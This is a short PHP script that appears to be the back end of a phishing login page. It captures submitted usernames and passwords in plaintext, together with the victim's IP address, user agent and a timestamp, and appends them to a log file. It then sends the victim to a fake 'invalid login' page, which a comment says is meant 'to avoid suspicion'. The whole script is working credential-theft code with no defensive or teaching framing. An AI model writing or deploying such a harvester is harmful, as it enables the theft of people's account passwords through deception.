<?php
// Log file location
$logFile = 'login_attempts.log';

// Capture user input
$username = isset($_POST['username']) ? $_POST['username'] : 'UNKNOWN';
$password = isset($_POST['password']) ? $_POST['password'] : 'UNKNOWN';

// Capture metadata
$ipAddress = $_SERVER['REMOTE_ADDR'];
$userAgent = $_SERVER['HTTP_USER_AGENT'];
$timestamp = date('Y-m-d H:i:s');

// Format log entry
$logEntry = "[$timestamp] IP: $ipAddress | Username: $username | Password: $password | User-Agent: $userAgent" . PHP_EOL;

// Write to log file
file_put_contents($logFile, $logEntry, FILE_APPEND);

// Optional: Simulate failed login response to avoid suspicion
header('Location: login.html?error=invalid');
exit();
?>
